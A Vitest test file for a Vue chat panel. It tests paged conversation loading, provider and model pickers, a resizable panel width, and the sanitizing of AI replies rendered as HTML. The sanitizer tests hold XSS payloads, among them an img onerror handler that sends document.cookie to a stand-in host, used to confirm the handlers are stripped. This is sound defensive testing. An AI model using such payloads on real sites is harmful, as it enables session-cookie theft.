/**
 * Two things the chat panel owns, in one file because they share a mount.
 *
 * ─── The conversation list walks pages (KOL-185) ─────────────────────────────
 * `loadConversations` was `conversations.value = await listConversations()`,
 * against a route with no cap and no cursor — every chat the account had ever
 * saved, in one response, and a failure swallowed by a bare `catch {}`. It now
 * walks `{ items, nextAfter }` the way `DraftList.vue` does: append, paint after
 * the first page, and a page that fails keeps what arrived and says so.
 *
 * What is pinned below: the request carries a `limit` and the previous page's
 * cursor; the first page is on screen while the second is still in flight; the
 * walk ends with every chat listed; a failed second page keeps the first and
 * puts a sentence under it; and a server from before the cursor — the client and
 * the API deploy independently — still answers a bare array that is read whole.
 *
 * ─── What an AI reply is allowed to put in the page (KOL-176) ────────────────
 *
 * The panel renders an assistant message as HTML — twice over, on two separate
 * `v-html` bindings: the settled message in the transcript, and the buffer as
 * it streams. Both used to be `marked.parse(text)` with nothing between them
 * and the DOM.
 *
 * A model's reply is not trusted input in a multi-tenant product. It is the
 * one place where workspace *content* comes back as *markup*: the tools quote
 * entity titles, summaries and block text into the reply, and in a workspace
 * with invites (KOL-124) that text was written by somebody else. A block
 * holding `<img src=x onerror=…>`, echoed back in an answer, used to execute
 * in the reader's session — no write needed, just a question about the entity.
 *
 * Both paths go through lib/markdown.js now. The allowlist itself is pinned in
 * lib/markdown.test.js; what is pinned here is that *both* bindings use it, and
 * that ordinary markdown in a reply still renders.
 *
 * Falsification: hand either binding `marked.parse(…)` again and the matching
 * case fails on the handler it renders.
 *
 * ─── What the header says when a provider has no models (KOL-125) ───────────
 * A provider whose models are read from its own server — a local Ollama — can
 * be configured and still have nothing to offer: not started yet, or started
 * with nothing pulled. The panel used to hide the model picker whenever the
 * list was empty, which on a keyed provider only ever meant "still loading";
 * now it says which, and the send button refuses a turn there would be no
 * model for. The empty state's advice changed with it, since "add API keys"
 * is advice for the one provider that has no key to add.
 *
 * ─── How wide the panel is, and who decides (KOL-197) ───────────────────────
 * `.chat-panel` was `position: fixed; right: 0; width: 380px` with one
 * `.sidebar-open { width: 560px }` step, so the surface that renders markdown,
 * code blocks and tool output was a narrow column on a 34" monitor and most of
 * a small laptop's screen — and the only control over it was whether the
 * conversation list happened to be open. Its left edge is a `role="separator"`
 * now, on the same four rules the list/detail split ships (KOL-190): a
 * percentage rather than pixels, both bounds hard, stored per browser, and a
 * stored value read but not trusted. Both panes share one implementation
 * (`composables/usePaneWidth.js`), so what is pinned here is this pane's half
 * of it — the right-hand edge's arithmetic, the sidebar staying an inset, and
 * the width reaching the layout's margin.
 */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { mount, flushPromises } from '@vue/test-utils';
import ChatPanel from './ChatPanel.vue';
import { getProviders, streamChat } from '../api/chat.js';
import { listConversations, CONVERSATION_PAGE_SIZE } from '../api/conversations.js';
import {
  CHAT_DEFAULT_PCT, CHAT_MAX_PCT, CHAT_MIN_PCT, CHAT_SIDEBAR_PX, CHAT_STEP_PCT,
  CHAT_STORAGE_KEY, SINGLE_COLUMN_QUERY,
} from '../composables/useChatWidth.js';

vi.mock('../api/chat.js', () => ({
  getProviders: vi.fn(),
  streamChat: vi.fn(),
}));

vi.mock('../api/conversations.js', () => ({
  listConversations: vi.fn(async () => []),
  createConversation: vi.fn(async () => ({ _id: 'c1', provider: 'anthropic', model: 'a-model', title: '' })),
  getConversation: vi.fn(),
  renameConversation: vi.fn(),
  deleteConversation: vi.fn(),
  generateTitle: vi.fn(async () => ({ title: 'A title' })),
  // The real module's value, so a test can assert the page size is sent without
  // restating it. 200 is `CONVERSATION_LIMIT_MAX` in the route.
  CONVERSATION_PAGE_SIZE: 200,
}));

const HOSTILE = [
  'Here is what the entity says:',
  '',
  '<img src="x" onerror="fetch(\'https://evil.example/\' + document.cookie)">',
  '<script>alert(1)</script>',
  '',
  '**That is all.**',
].join('\n');

beforeEach(() => {
  vi.clearAllMocks();
  localStorage.setItem('INLINE_EDIT_LOG_LEVEL', 'off');
  localStorage.setItem('CHAT_PANEL_LOG_LEVEL', 'off');
  // The panel's left edge logs its moves at light (KOL-197), on the same terms. The stored width
  // goes with it: `localStorage` lives for the whole file, so a case that drags the edge would
  // otherwise decide where the next case's panel starts.
  localStorage.setItem('CHAT_WIDTH_LOG_LEVEL', 'off');
  localStorage.removeItem(CHAT_STORAGE_KEY);
  getProviders.mockResolvedValue([
    { id: 'anthropic', name: 'Anthropic', defaultModel: 'a-model', models: ['a-model'] },
  ]);
  // Reset, not just clear: a `…Once` queued by a list test must not survive into
  // the next one, where a stray second page would be read as this panel's.
  listConversations.mockReset();
  listConversations.mockResolvedValue([]);
});

/** A promise this test settles by hand, so a reply can sit half-streamed. */
function deferred() {
  let settle;
  const promise = new Promise((resolve) => { settle = resolve; });
  return { promise, settle };
}

/**
 * Mounts the panel, sends a question, and leaves the reply mid-stream.
 * `release()` finishes it, which is what moves the text onto the settled path.
 */
async function askAndStream(reply, question = 'What does the entity say?') {
  const held = deferred();
  streamChat.mockImplementation(async function* () {
    yield { type: 'delta', content: reply };
    await held.promise;
    yield { type: 'done' };
  });

  const wrapper = mount(ChatPanel, { props: { open: true } });
  await flushPromises();

  await wrapper.get('.chat-input').setValue(question);
  await wrapper.get('.send-btn').trigger('click');
  await flushPromises();

  return {
    wrapper,
    release: async () => {
      held.settle();
      await flushPromises();
    },
  };
}

const assistantHtml = (wrapper) => wrapper.get('.chat-msg.assistant .msg-content').html();

/** Mounts the panel and lets whatever `onMounted` started settle. */
async function mountPanel() {
  const wrapper = mount(ChatPanel, { props: { open: true } });
  await flushPromises();
  return wrapper;
}

/** The titles the sidebar is showing, in the order it shows them. */
const listedTitles = (wrapper) => wrapper.findAll('.convo-title').map(el => el.text());

/** One chat row as `GET /conversations` serves it. */
const chat = (n, at) => ({
  _id: `c${n}`,
  title: `Chat ${n}`,
  autoTitle: true,
  provider: 'anthropic',
  model: 'a-model',
  createdAt: at,
  updatedAt: at,
});

/** The cursor a page hands over: this route's is compound, not a bare id. */
const cursorFor = (row) => ({ updatedAt: row.updatedAt, _id: row._id });

const PAGE_1 = [chat(1, '2026-03-01T10:00:00.000Z'), chat(2, '2026-03-01T09:00:00.000Z')];
const PAGE_2 = [chat(3, '2026-03-01T08:00:00.000Z')];
const CURSOR = cursorFor(PAGE_1[1]);

describe('ChatPanel conversation list', () => {
  it('asks for a page, then asks for the next one with the cursor it was given', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockResolvedValueOnce({ items: PAGE_2, nextAfter: null });

    await mountPanel();

    expect(listConversations).toHaveBeenCalledTimes(2);
    expect(listConversations).toHaveBeenNthCalledWith(1, { limit: CONVERSATION_PAGE_SIZE, after: null });
    expect(listConversations).toHaveBeenNthCalledWith(2, { limit: CONVERSATION_PAGE_SIZE, after: CURSOR });
  });

  it('ends a two-page load with every chat listed, in the order they were served', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockResolvedValueOnce({ items: PAGE_2, nextAfter: null });

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
    expect(wrapper.find('.sidebar-empty').exists()).toBe(false);
    expect(wrapper.find('.sidebar-error').exists()).toBe(false);
  });

  it('paints the first page while the second is still in flight', async () => {
    const held = deferred();
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockImplementationOnce(() => held.promise);

    const wrapper = await mountPanel();

    // The point of appending rather than assigning at the end: a reader with a
    // long history gets their recent chats immediately.
    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2']);
    expect(wrapper.find('.sidebar-empty').exists()).toBe(false);

    held.settle({ items: PAGE_2, nextAfter: null });
    await flushPromises();
    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
  });

  it('keeps the first page when the second one fails, and says the list is short', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockRejectedValueOnce(new Error('503 Service Unavailable'));

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2']);
    expect(wrapper.get('.sidebar-error').text()).toContain('Some of your conversations could not be loaded');
    // The rows that arrived are the only way back into those conversations, so
    // the sentence must not replace them — and must not claim the list is empty.
    expect(wrapper.find('.sidebar-empty').exists()).toBe(false);
  });

  it('a retry after a failed page reloads the walk', async () => {
    listConversations
      .mockResolvedValueOnce({ items: PAGE_1, nextAfter: CURSOR })
      .mockRejectedValueOnce(new Error('503 Service Unavailable'))
      .mockResolvedValueOnce({ items: [...PAGE_1, ...PAGE_2], nextAfter: null });

    const wrapper = await mountPanel();
    expect(wrapper.find('.sidebar-error').exists()).toBe(true);

    await wrapper.get('.sidebar-retry').trigger('click');
    await flushPromises();

    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
    expect(wrapper.find('.sidebar-error').exists()).toBe(false);
  });

  it('says so when the very first page fails, with nothing to keep', async () => {
    listConversations.mockRejectedValueOnce(Object.assign(new Error('Unauthorized'), { status: 401 }));

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual([]);
    expect(wrapper.get('.sidebar-error').text()).toContain('Your session has expired');
  });

  it('reads a bare array as the whole answer, for an API from before the cursor', async () => {
    // The client and the API deploy independently (Netlify and Railway), so a
    // browser on this build can be talking to an older server, which answers the
    // unpaged array however it is asked. Then there is nothing to page.
    listConversations.mockResolvedValueOnce([...PAGE_1, ...PAGE_2]);

    const wrapper = await mountPanel();

    expect(listConversations).toHaveBeenCalledTimes(1);
    expect(listedTitles(wrapper)).toEqual(['Chat 1', 'Chat 2', 'Chat 3']);
  });

  it('still says the list is empty when it really is', async () => {
    listConversations.mockResolvedValueOnce({ items: [], nextAfter: null });

    const wrapper = await mountPanel();

    expect(listedTitles(wrapper)).toEqual([]);
    expect(wrapper.get('.sidebar-empty').text()).toContain('No conversations yet');
    expect(wrapper.find('.sidebar-error').exists()).toBe(false);
  });
});

describe('ChatPanel assistant markdown', () => {
  it('sanitizes the reply while it is still streaming', async () => {
    const { wrapper } = await askAndStream(HOSTILE);

    // The streaming message is the one on screen: the buffer is not pushed
    // into `messages` until the stream is done.
    const html = assistantHtml(wrapper);
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('<img');
    expect(wrapper.text()).toContain('Here is what the entity says:');
  });

  it('sanitizes the reply once it has settled into the transcript', async () => {
    const { wrapper, release } = await askAndStream(HOSTILE);
    await release();

    // Streaming is over, so this is the stored message, rendered by the other
    // binding.
    expect(wrapper.find('.cursor').exists()).toBe(false);
    const html = assistantHtml(wrapper);
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('<strong>That is all.</strong>');
  });

  it('still renders ordinary markdown in a reply', async () => {
    const { wrapper, release } = await askAndStream([
      '### Three gauges',
      '',
      '1. broad',
      '2. standard',
      '',
      '```js',
      'const gauge = 1676;',
      '```',
      '',
      'See [the entity](/entities/abc).',
    ].join('\n'));
    await release();

    const html = assistantHtml(wrapper);
    expect(html).toContain('<h3>Three gauges</h3>');
    expect(html).toContain('<li>broad</li>');
    expect(html).toContain('class="language-js"');
    expect(html).toContain('href="/entities/abc"');
  });

  it('leaves the question the user typed as text, not markup', async () => {
    const typed = '**bold** <img src=x onerror="alert(1)">';
    const { wrapper } = await askAndStream('Fine.', typed);

    // The user's own message is interpolated, not `v-html`'d — it must stay
    // that way, and a test here is cheaper than noticing later.
    const user = wrapper.get('.chat-msg.user .msg-content');
    expect(user.html()).not.toContain('<strong>');
    expect(user.html()).not.toContain('<img');
    expect(user.text()).toBe(typed);
  });
});

describe('ChatPanel provider and model pickers', () => {
  /** What `GET /chat/providers` serves for a reachable Ollama with nothing pulled. */
  const EMPTY_OLLAMA = { id: 'ollama', name: 'Ollama (local)', models: [], defaultModel: null };

  it('tells a deployment with nothing configured that a base URL is also a way in', async () => {
    getProviders.mockResolvedValue([]);
    const wrapper = await mountPanel();

    const empty = wrapper.get('.chat-empty').text();
    expect(empty).toMatch(/API key/i);
    // The half that was missing: the provider that needs no key at all.
    expect(empty).toMatch(/base\s*URL/i);
    expect(empty).toMatch(/OLLAMA_BASE_URL/);
  });

  it('says a configured provider has no models pulled rather than rendering nothing', async () => {
    getProviders.mockResolvedValue([EMPTY_OLLAMA]);
    const wrapper = await mountPanel();

    // The provider is on the menu — being unreachable or empty is not the
    // same as being unconfigured, and the picker is how its owner sees that.
    expect(wrapper.find('.provider-select').exists()).toBe(true);
    expect(wrapper.find('.model-select').exists()).toBe(false);
    expect(wrapper.get('.model-empty').text()).toBe('no models pulled');
    // And the panel is usable: this is a state to read, not an error page.
    expect(wrapper.find('.chat-empty').exists()).toBe(false);
    expect(wrapper.find('.chat-input').exists()).toBe(true);
  });

  it('refuses to send a turn there is no model for', async () => {
    getProviders.mockResolvedValue([EMPTY_OLLAMA]);
    const wrapper = await mountPanel();

    await wrapper.get('.chat-input').setValue('What is in this wiki?');
    // Typed and still disabled: the turn would be a 503 from the server, so
    // the button says no first.
    expect(wrapper.get('.send-btn').attributes('disabled')).toBeDefined();
    expect(streamChat).not.toHaveBeenCalled();
  });

  it('still shows the model picker for a provider that has models', async () => {
    getProviders.mockResolvedValue([
      { id: 'ollama', name: 'Ollama (local)', models: ['llama3.2:3b', 'qwen2.5:3b'], defaultModel: 'llama3.2:3b' },
    ]);
    const wrapper = await mountPanel();

    const options = wrapper.findAll('.model-select option').map(o => o.text());
    expect(options).toEqual(['llama3.2:3b', 'qwen2.5:3b']);
    expect(wrapper.find('.model-empty').exists()).toBe(false);

    await wrapper.get('.chat-input').setValue('Hello');
    expect(wrapper.get('.send-btn').attributes('disabled')).toBeUndefined();
  });
});

/**
 * How wide the chat panel is (KOL-197).
 *
 * What is pinned here is the control, not the stylesheet: a drag that moves the width and stops
 * at both bounds, the keys that reach it without a pointer (the rule KOL-187 set for the block
 * handle), the stored width restored on the next mount, a stored value this version will not
 * trust, the conversation sidebar adding to that width instead of replacing it, and the one mode
 * where the separator must not exist at all.
 *
 * Two things the environment does not provide, and both matter to what is being asserted:
 *   - the panel is `position: fixed`, so the track a pointer position is a percentage of is the
 *     *window* and not an element. jsdom's `innerWidth` is pinned to 1000 below so the arithmetic
 *     under test is the real one against a round number.
 *   - jsdom 26 has no `window.matchMedia` at all. Its absence reads as "not single-column", which
 *     is what every case but the mobile one wants; the mobile case installs a stub and asserts
 *     the panel asked for the same query the stylesheet switches on.
 */
const CHAT_SEPARATOR = '.chat-separator';
const TRACK_PX = 1000;

/** Mounts an open panel and lets whatever `onMounted` started settle. */
async function openPanel({ attach = false } = {}) {
  const wrapper = mount(ChatPanel, { props: { open: true }, ...(attach ? { attachTo: document.body } : {}) });
  await flushPromises();
  return wrapper;
}

/** A whole drag: down on the edge, a move, and up. `toX` is in window pixels. */
const dragTo = async (wrapper, toX) => {
  await wrapper.get(CHAT_SEPARATOR).trigger('pointerdown', { clientX: 400 });
  window.dispatchEvent(new MouseEvent('pointermove', { clientX: toX }));
  window.dispatchEvent(new MouseEvent('pointerup', { clientX: toX }));
  await wrapper.vm.$nextTick();
};

const panelWidth = (wrapper) => wrapper.get('.chat-panel').element.style.width;
const valueNow = (wrapper) => wrapper.get(CHAT_SEPARATOR).attributes('aria-valuenow');
/** What `WikiLayout`'s `margin-right` reads, so the wiki is not covered by a widened panel. */
const publishedWidth = () => document.documentElement.style.getPropertyValue('--chat-panel-width');

describe('ChatPanel width', () => {
  let realInnerWidth;

  beforeEach(() => {
    realInnerWidth = Object.getOwnPropertyDescriptor(window, 'innerWidth');
    Object.defineProperty(window, 'innerWidth', { configurable: true, writable: true, value: TRACK_PX });
  });

  afterEach(() => {
    if (realInnerWidth) Object.defineProperty(window, 'innerWidth', realInnerWidth);
    delete window.matchMedia;
    document.documentElement.style.removeProperty('--chat-panel-width');
  });

  it('names what it moves and reports the panel’s share of the window in percent', async () => {
    const wrapper = await openPanel();
    const separator = wrapper.get(CHAT_SEPARATOR);

    expect(separator.attributes('role')).toBe('separator');
    expect(separator.attributes('aria-orientation')).toBe('vertical');
    // Not "Separator": the role already says that, and the name is the only place a
    // screen-reader user is told which edge this is.
    expect(separator.attributes('aria-label')).toMatch(/chat panel/i);
    expect(separator.attributes('tabindex')).toBe('0');
    expect(separator.attributes('aria-valuenow')).toBe(String(CHAT_DEFAULT_PCT));
    expect(separator.attributes('aria-valuemin')).toBe(String(CHAT_MIN_PCT));
    expect(separator.attributes('aria-valuemax')).toBe(String(CHAT_MAX_PCT));
    // The announced value and the rendered one are the same number, not two.
    expect(panelWidth(wrapper)).toBe(`${CHAT_DEFAULT_PCT}%`);
  });

  it('is absent until the panel is open', async () => {
    const wrapper = mount(ChatPanel, { props: { open: false } });
    await flushPromises();
    expect(wrapper.find(CHAT_SEPARATOR).exists()).toBe(false);

    await wrapper.setProps({ open: true });

    expect(wrapper.find(CHAT_SEPARATOR).exists()).toBe(true);
  });

  it('a pointer drag moves the width to where the pointer is, measured from the right', async () => {
    const wrapper = await openPanel();

    // The panel is anchored to the right edge: a pointer 400px into a 1000px window leaves 600px
    // of panel, not 400. Getting this backwards is the one arithmetic difference from KOL-190.
    await dragTo(wrapper, 400);

    expect(panelWidth(wrapper)).toBe('60%');
    expect(valueNow(wrapper)).toBe('60');
  });

  it('clamps at both ends, so the panel can be neither squeezed shut nor taken over the window', async () => {
    const wrapper = await openPanel();

    await dragTo(wrapper, TRACK_PX - 4);
    expect(panelWidth(wrapper)).toBe(`${CHAT_MIN_PCT}%`);

    await dragTo(wrapper, 4);
    expect(panelWidth(wrapper)).toBe(`${CHAT_MAX_PCT}%`);
  });

  it('moves one step per arrow press, with focus still on the separator', async () => {
    const wrapper = await openPanel({ attach: true });
    const separator = wrapper.get(CHAT_SEPARATOR);
    separator.element.focus();

    // Left moves the edge left, which on a pane anchored to the right is a *wider* panel.
    await separator.trigger('keydown', { key: 'ArrowLeft' });
    expect(valueNow(wrapper)).toBe(String(CHAT_DEFAULT_PCT + CHAT_STEP_PCT));
    // Without this the second press of a run would have nothing focused to fire from.
    expect(document.activeElement).toBe(separator.element);

    await separator.trigger('keydown', { key: 'ArrowRight' });
    await separator.trigger('keydown', { key: 'ArrowRight' });
    expect(valueNow(wrapper)).toBe(String(CHAT_DEFAULT_PCT - CHAT_STEP_PCT));
    expect(document.activeElement).toBe(separator.element);

    wrapper.unmount();
  });

  it('Home and End reach each bound in one press', async () => {
    const wrapper = await openPanel({ attach: true });
    const separator = wrapper.get(CHAT_SEPARATOR);
    separator.element.focus();

    // Home takes the edge as far left as it goes, which is the panel at its widest — the same
    // direction the Left arrow moves it, so the key and the edge never disagree.
    await separator.trigger('keydown', { key: 'Home' });
    expect(valueNow(wrapper)).toBe(String(CHAT_MAX_PCT));

    await separator.trigger('keydown', { key: 'End' });
    expect(valueNow(wrapper)).toBe(String(CHAT_MIN_PCT));
    expect(document.activeElement).toBe(separator.element);

    wrapper.unmount();
  });

  it('announces the same quantity it stores', async () => {
    const wrapper = await openPanel();

    await dragTo(wrapper, 350);

    // One number, three places: the stored key, `aria-valuenow`, and the rendered width.
    expect(localStorage.getItem(CHAT_STORAGE_KEY)).toBe('65');
    expect(valueNow(wrapper)).toBe('65');
    expect(panelWidth(wrapper)).toBe('65%');
  });

  it('keeps a moved width for the next mount', async () => {
    const first = await openPanel();
    await dragTo(first, 300);
    expect(localStorage.getItem(CHAT_STORAGE_KEY)).toBe('70');
    first.unmount();

    const second = await openPanel();

    expect(panelWidth(second)).toBe('70%');
    expect(valueNow(second)).toBe('70');
  });

  it('falls back to the default for a stored value it cannot read, and leaves the key alone', async () => {
    localStorage.setItem(CHAT_STORAGE_KEY, 'half the screen');

    const wrapper = await openPanel();

    expect(panelWidth(wrapper)).toBe(`${CHAT_DEFAULT_PCT}%`);
    // Nothing is written back: a key this version does not understand is not evidence of what the
    // reader wanted, and rewriting it would throw away whatever wrote it.
    expect(localStorage.getItem(CHAT_STORAGE_KEY)).toBe('half the screen');
  });

  it('falls back to the default for a stored value out of range, and leaves the key alone', async () => {
    localStorage.setItem(CHAT_STORAGE_KEY, String(CHAT_MAX_PCT + 15));

    const wrapper = await openPanel();

    expect(panelWidth(wrapper)).toBe(`${CHAT_DEFAULT_PCT}%`);
    expect(valueNow(wrapper)).toBe(String(CHAT_DEFAULT_PCT));
    expect(localStorage.getItem(CHAT_STORAGE_KEY)).toBe(String(CHAT_MAX_PCT + 15));
  });

  it('adds the conversation sidebar to the stored width instead of replacing it', async () => {
    const wrapper = await openPanel();
    await dragTo(wrapper, 450);
    expect(panelWidth(wrapper)).toBe('55%');

    await wrapper.get('.sidebar-toggle').trigger('click');

    // 380 → 560 was the old behaviour: a width the reader could not choose overwriting one they
    // could. The sidebar is an inset of the panel now, so the chat column keeps its 55%.
    expect(panelWidth(wrapper)).toBe(`calc(55% + ${CHAT_SIDEBAR_PX}px)`);
    expect(valueNow(wrapper)).toBe('55');
    expect(localStorage.getItem(CHAT_STORAGE_KEY)).toBe('55');

    await wrapper.get('.sidebar-toggle').trigger('click');
    expect(panelWidth(wrapper)).toBe('55%');
  });

  it('publishes the stored width for the layout’s margin, and takes it back on unmount', async () => {
    const wrapper = await openPanel();
    expect(publishedWidth()).toBe(`${CHAT_DEFAULT_PCT}%`);

    await dragTo(wrapper, 200);

    // Without this the detail panel would keep a 380px margin under an 80% panel — the entity
    // the reader widened the chat to ask about, covered by the chat.
    expect(publishedWidth()).toBe('80%');
    // The sidebar is not in it: that one slides over the wiki rather than pushing it away, as
    // the 380px did not follow the 560px before this.
    await wrapper.get('.sidebar-toggle').trigger('click');
    expect(publishedWidth()).toBe('80%');

    wrapper.unmount();
    expect(publishedWidth()).toBe('');
  });

  it('is not rendered in the mobile single-column mode, where the panel is the whole screen', async () => {
    const asked = [];
    window.matchMedia = vi.fn((query) => {
      asked.push(query);
      return {
        media: query, matches: true, onchange: null,
        addEventListener: vi.fn(), removeEventListener: vi.fn(),
        addListener: vi.fn(), removeListener: vi.fn(), dispatchEvent: () => true,
      };
    });

    const wrapper = await openPanel();

    expect(wrapper.find('.chat-panel').exists()).toBe(true);
    expect(wrapper.find(CHAT_SEPARATOR).exists()).toBe(false);
    // The same query the stylesheet switches the full-width panel on; two spellings of "mobile
    // portrait" is how a separator with nothing to move comes back on a phone.
    expect(asked).toContain(SINGLE_COLUMN_QUERY);
  });

  it('names the key as the source of a move at the light tier', async () => {
    localStorage.setItem('CHAT_WIDTH_LOG_LEVEL', 'light');
    const wrapper = await openPanel({ attach: true });
    const separator = wrapper.get(CHAT_SEPARATOR);
    separator.element.focus();
    const said = vi.spyOn(console, 'log').mockImplementation(() => {});

    await separator.trigger('keydown', { key: 'ArrowLeft' });

    const lines = said.mock.calls.map(([line]) => String(line)).filter((l) => l.startsWith('[chat-width:'));
    expect(lines).toHaveLength(1);
    expect(lines[0]).toContain('[chat-width:light]');
    expect(lines[0]).toContain(`${CHAT_DEFAULT_PCT + CHAT_STEP_PCT}%`);
    expect(lines[0]).toContain('Left arrow');
    said.mockRestore();
    wrapper.unmount();
  });

  it('names the pointer as the source of a move at the light tier', async () => {
    localStorage.setItem('CHAT_WIDTH_LOG_LEVEL', 'light');
    const wrapper = await openPanel();
    const said = vi.spyOn(console, 'log').mockImplementation(() => {});

    await dragTo(wrapper, 600);

    const lines = said.mock.calls.map(([line]) => String(line)).filter((l) => l.startsWith('[chat-width:'));
    expect(lines).toHaveLength(1);
    expect(lines[0]).toContain('40%');
    expect(lines[0]).toMatch(/pointer/i);
    said.mockRestore();
  });

  it('stays quiet at the off tier', async () => {
    const wrapper = await openPanel();
    const said = vi.spyOn(console, 'log').mockImplementation(() => {});

    await dragTo(wrapper, 600);

    expect(said.mock.calls.filter(([line]) => String(line).startsWith('[chat-width:'))).toHaveLength(0);
    said.mockRestore();
  });
});
